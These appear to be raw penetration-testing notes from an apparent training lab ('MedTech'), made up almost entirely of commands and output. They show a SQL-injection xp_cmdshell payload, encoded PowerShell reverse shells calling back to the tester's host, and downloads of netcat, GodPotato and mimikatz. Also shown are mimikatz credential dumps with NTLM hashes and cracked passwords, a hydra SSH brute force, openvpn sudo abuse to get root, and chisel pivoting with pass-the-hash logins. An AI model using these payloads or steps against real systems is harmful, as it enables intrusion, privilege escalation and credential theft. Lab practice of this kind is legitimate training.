└─$ nmap -p- -sSCV 192.168.110.120  --min-rate 999

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey: 
|   3072 20:16:96:e2:45:b1:af:ff:32:d5:f1:8a:9b:30:16:f9 (RSA)
|   256 4b:8a:b0:72:e8:f2:a8:22:6b:f7:c2:13:e0:65:32:a7 (ECDSA)
|_  256 93:c7:17:73:93:5a:53:10:ea:bf:ff:75:6b:01:5d:4e (ED25519)
80/tcp open  http    WEBrick httpd 1.6.1 (Ruby 2.7.4 (2021-07-07))
|_http-title: PAW! (PWK Awesome Website)
|_http-server-header: WEBrick/1.6.1 (Ruby/2.7.4/2021-07-07)



└─$ nmap -p- -sSCV 192.168.110.121  --min-rate 999
PORT      STATE SERVICE       VERSION
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: MedTech
| http-methods: 
|_  Potentially risky methods: TRACE
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
5986/tcp  open  ssl/wsmans?
| tls-alpn: 
|   h2
|_  http/1.1
| ssl-cert: Subject: commonName=Cloudbase-Init WinRM
| Not valid before: 2026-11-25T14:02:12
|_Not valid after:  2036-11-23T14:02:12
|_ssl-date: TLS randomness does not represent time
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49671/tcp open  msrpc         Microsoft Windows RPC
49677/tcp open  msrpc         Microsoft Windows RPC
49692/tcp open  msrpc         Microsoft Windows RPC

└─$ nmap -p- -sSCV 192.168.110.122  --min-rate 999
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 8.9p1 Ubuntu 3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 28:03:18:6b:b4:22:46:00:b6:6f:c6:16:ff:49:c3:45 (ECDSA)
|_  256 ba:47:3f:68:f3:02:46:2e:e4:42:e2:df:57:ee:75:13 (ED25519)
1194/tcp open  openvpn?



For 121, port 80, the login page of username vuln to SQLI , try xp_cmdshell

admin'; exec xp_cmdshell 'ping 192.168.45.213'; --

─$ sudo tcpdump -i tun0 
16:37:31.662364 IP 192.168.110.121.http > 192.168.45.213.35692: Flags [.], ack 3786, win 8195, length 0
16:37:31.702001 IP 192.168.110.121 > 192.168.45.213: ICMP echo request, id 256, seq 7, length 40
16:37:31.702025 IP 192.168.45.213 > 192.168.110.121: ICMP echo reply, id 256, seq 7, length 40
16:37:32.719902 IP 192.168.110.121 > 192.168.45.213: ICMP echo request, id 256, seq 8, length 40
16:37:32.719960 IP 192.168.45.213 > 192.168.110.121: ICMP echo reply, id 256, seq 8, length 40
16:37:33.743344 IP 192.168.110.121 > 192.168.45.213: ICMP echo request, id 256, seq 9, length 40
16:37:33.743359 IP 192.168.45.213 > 192.168.110.121: ICMP echo reply, id 256, seq 9, length 40
16:37:34.767268 IP 192.168.110.121 > 192.168.45.213: ICMP echo request, id 256, seq 10, length 40
16:37:34.767288 IP 192.168.45.213 > 192.168.110.121: ICMP echo reply, id 256, seq 10, length 40

admin'; exec xp_cmdshell 'powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5ADIALgAxADYAOAAuADQANQAuADIAMQAzACIALAA4ADgAMgAxACkAOwAkAHMAdAByAGUAYQBtACAAPQAgACQAYwBsAGkAZQBuAHQALgBHAGUAdABTAHQAcgBlAGEAbQAoACkAOwBbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACAAMAAuAC4ANgA1ADUAMwA1AHwAJQB7ADAAfQA7AHcAaABpAGwAZQAoACgAJABpACAAPQAgACQAcwB0AHIAZQBhAG0ALgBSAGUAYQBkACgAJABiAHkAdABlAHMALAAgADAALAAgACQAYgB5AHQAZQBzAC4ATABlAG4AZwB0AGgAKQApACAALQBuAGUAIAAwACkAewA7ACQAZABhAHQAYQAgAD0AIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAAtAFQAeQBwAGUATgBhAG0AZQAgAFMAeQBzAHQAZQBtAC4AVABlAHgAdAAuAEEAUwBDAEkASQBFAG4AYwBvAGQAaQBuAGcAKQAuAEcAZQB0AFMAdAByAGkAbgBnACgAJABiAHkAdABlAHMALAAwACwAIAAkAGkAKQA7ACQAcwBlAG4AZABiAGEAYwBrACAAPQAgACgAaQBlAHgAIAAkAGQAYQB0AGEAIAAyAD4AJgAxACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcAIAApADsAJABzAGUAbgBkAGIAYQBjAGsAMgAgAD0AIAAkAHMAZQBuAGQAYgBhAGMAawAgACsAIAAiAFAAUwAgACIAIAArACAAKABwAHcAZAApAC4AUABhAHQAaAAgACsAIAAiAD4AIAAiADsAJABzAGUAbgBkAGIAeQB0AGUAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQAaQBuAGcAXQA6ADoAQQBTAEMASQBJACkALgBHAGUAdABCAHkAdABlAHMAKAAkAHMAZQBuAGQAYgBhAGMAawAyACkAOwAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAwACwAJABzAGUAbgBkAGIAeQB0AGUALgBMAGUAbgBnAHQAaAApADsAJABzAHQAcgBlAGEAbQAuAEYAbAB1AHMAaAAoACkAfQA7ACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAA=='; --

└─$ nc -nvlp 8821                                 
listening on [any] 8821 ...
connect to [192.168.45.213] from (UNKNOWN) [192.168.110.121] 53020
whoami
nt service\mssql$sqlexpress
PS C:\Windows\system32> 

//since we donot have rdp to the host, we have to upgrade the shell to interacitve one, and use new version mimikattz. and ran it as admin

on kali:
stty raw -echo; (stty size; cat) | nc -lvnp 3001

on target:
./ConPtyShell.exe 192.168.45.203 8823

Start-Process powershell -Verb runAs

mimikatz # privilege::debug
Privilege '20' OK

mimikatz # 'sekurlsa::logonpasswords


Authentication Id : 0 ; 131977 (00000000:00020389)
Session           : Service from 0
User Name         : joe
Domain            : MEDTECH
Logon Server      : DC01
Logon Time        : 12/1/2026 5:03:59 AM
SID               : S-1-5-21-976142013-3766213998-138799841-1106
        msv :
         [00000003] Primary
         * Username : joe
         * Domain   : MEDTECH
         * NTLM     : 08d7a47a6f9f66b97b1bae4178747494

hashcat -m 1000 hash ~/tools/rockyou.txt
08d7a47a6f9f66b97b1bae4178747494:Flowers1 

mimikatz # lsadump::sam
Domain : WEB02
SysKey : 15e1050a6b4a11f2c1ebe8aaa2a80fc5
Local SID : S-1-5-21-1364059446-3280107051-2039649012

RID  : 000001f4 (500)
User : Administrator
  Hash NTLM: b2c03054c306ac8fc5f9d188710b0168


RID  : 000003e8 (1000)
User : offsec
  Hash NTLM: 2892d26cdf84d7a70e2eb3b9f05c425e

─$ netexec smb 192.168.149.121 -u joe -p 'Flowers1' --shares
SMB         192.168.149.121 445    WEB02            [*] Windows Server 2022 Build 20348 x64 (name:WEB02) (domain:medtech.com) (signing:False) (SMBv1:None)
SMB         192.168.149.121 445    WEB02            [+] medtech.com\joe:Flowers1 
SMB         192.168.149.121 445    WEB02            [*] Enumerated shares
SMB         192.168.149.121 445    WEB02            Share           Permissions     Remark
SMB         192.168.149.121 445    WEB02            -----           -----------     ------
SMB         192.168.149.121 445    WEB02            ADMIN$                          Remote Admin
SMB         192.168.149.121 445    WEB02            C$                              Default share
SMB         192.168.149.121 445    WEB02            IPC$            READ            Remote IPC



PS C:\inetpub\wwwroot> cat web.config
server=localhost\SQLEXPRESS;
database=webapp;
uid=sa;
password=WhileChirpTuesday218

PS C:\inetpub\wwwroot> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeManageVolumePrivilege       Perform volume maintenance tasks          Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled

wget http://192.168.45.213/nc64.exe -o nc.exe
wget http://192.168.45.213/GodPotato-NET4.exe -o g.exe

nc.exe -e cmd.exe 192.168.45.213 8822 

ConPtyShell.exe
//use this tty tool to as powershell as admin and run mimikatz.


use the recerse shell again to get the SYSTEM shell.
.\g.exe -cmd "powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5ADIALgAxADYAOAAuADQANQAuADIAMAAzACIALAA4ADgAMgAyACkAOwAkAHMAdAByAGUAYQBtACAAPQAgACQAYwBsAGkAZQBuAHQALgBHAGUAdABTAHQAcgBlAGEAbQAoACkAOwBbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACAAMAAuAC4ANgA1ADUAMwA1AHwAJQB7ADAAfQA7AHcAaABpAGwAZQAoACgAJABpACAAPQAgACQAcwB0AHIAZQBhAG0ALgBSAGUAYQBkACgAJABiAHkAdABlAHMALAAgADAALAAgACQAYgB5AHQAZQBzAC4ATABlAG4AZwB0AGgAKQApACAALQBuAGUAIAAwACkAewA7ACQAZABhAHQAYQAgAD0AIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAAtAFQAeQBwAGUATgBhAG0AZQAgAFMAeQBzAHQAZQBtAC4AVABlAHgAdAAuAEEAUwBDAEkASQBFAG4AYwBvAGQAaQBuAGcAKQAuAEcAZQB0AFMAdAByAGkAbgBnACgAJABiAHkAdABlAHMALAAwACwAIAAkAGkAKQA7ACQAcwBlAG4AZABiAGEAYwBrACAAPQAgACgAaQBlAHgAIAAkAGQAYQB0AGEAIAAyAD4AJgAxACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcAIAApADsAJABzAGUAbgBkAGIAYQBjAGsAMgAgAD0AIAAkAHMAZQBuAGQAYgBhAGMAawAgACsAIAAiAFAAUwAgACIAIAArACAAKABwAHcAZAApAC4AUABhAHQAaAAgACsAIAAiAD4AIAAiADsAJABzAGUAbgBkAGIAeQB0AGUAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQAaQBuAGcAXQA6ADoAQQBTAEMASQBJACkALgBHAGUAdABCAHkAdABlAHMAKAAkAHMAZQBuAGQAYgBhAGMAawAyACkAOwAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAwACwAJABzAGUAbgBkAGIAeQB0AGUALgBMAGUAbgBnAHQAaAApADsAJABzAHQAcgBlAGEAbQAuAEYAbAB1AHMAaAAoACkAfQA7ACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAA=="



└─$ nc -nvlp 8822            
listening on [any] 8822 ...
connect to [192.168.45.213] from (UNKNOWN) [192.168.110.121] 53161
whoami
nt authority\system


PS C:\Windows\system32> net user

User accounts for \\WEB02

-------------------------------------------------------------------------------
Admin                    Administrator            cloudbase-init           
DefaultAccount           Guest                    offsec    

wget http://192.168.45.213/mimikatz.exe -o m.exe
//cannot run mimikatz.exe on the target.




122

└─$ hydra 192.168.110.122 -l offsec -P ~/tools/rockyou.txt ssh
Hydra v9.6 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-11-26 17:31:34
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:1/p:14344399), ~896525 tries per task
[DATA] attacking ssh://192.168.110.122:22/
[22][ssh] host: 192.168.110.122   login: offsec   password: password
1 of 1 target successfully completed, 1 valid password found

ssh offsec@192.168.110.122

User offsec may run the following commands on lab-pwk2-student-challenge1-122-vpn-246-060:
    (ALL : ALL) /usr/sbin/openvpn

sudo openvpn --dev null --script-security 2 --up '/bin/sh -s'

# id
uid=0(root) gid=0(root) groups=0(root)



sudo proxychains4 nmap -vvv -sT  3389 -Pn 172.16.163.11

Not shown: 995 closed tcp ports (conn-refused)
PORT     STATE SERVICE      REASON
135/tcp  open  msrpc        syn-ack
139/tcp  open  netbios-ssn  syn-ack
445/tcp  open  microsoft-ds syn-ack
5985/tcp open  wsman        syn-ack
5986/tcp open  wsmans       syn-ack

└─$ sudo proxychains4  netexec smb 172.16.163.11 -u offsec -p 'password' --shares
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:9999  ...  172.16.163.11:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9999  ...  172.16.163.11:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9999  ...  172.16.163.11:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9999  ...  172.16.163.11:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9999  ...  172.16.163.11:135  ...  OK
SMB         172.16.163.11   445    FILES02          [*] Windows Server 2022 Build 20348 x64 (name:FILES02) (domain:medtech.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:9999  ...  172.16.163.11:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9999  ...  172.16.163.11:445  ...  OK
SMB         172.16.163.11   445    FILES02          [-] medtech.com\offsec:password STATUS_LOGON_FAILURE 


┌──(ed㉿kali)-[/tmp]
└─$ /usr/bin/chisel server -port 8002 --reverse

 evil-winrm -i 192.168.149.121 -u Administrator -H 'b2c03054c306ac8fc5f9d188710b0168
*Evil-WinRM* PS C:\temp> .\chisel.exe client 192.168.45.203:8002 R:socks


proxychains4 evil-winrm -i 172.16.149.11 -u joe -p Flowers1

Backup      goomba                       6872 Backup Completed. NTLM: 8e9e1516818ce4e54247e71e71b5f436
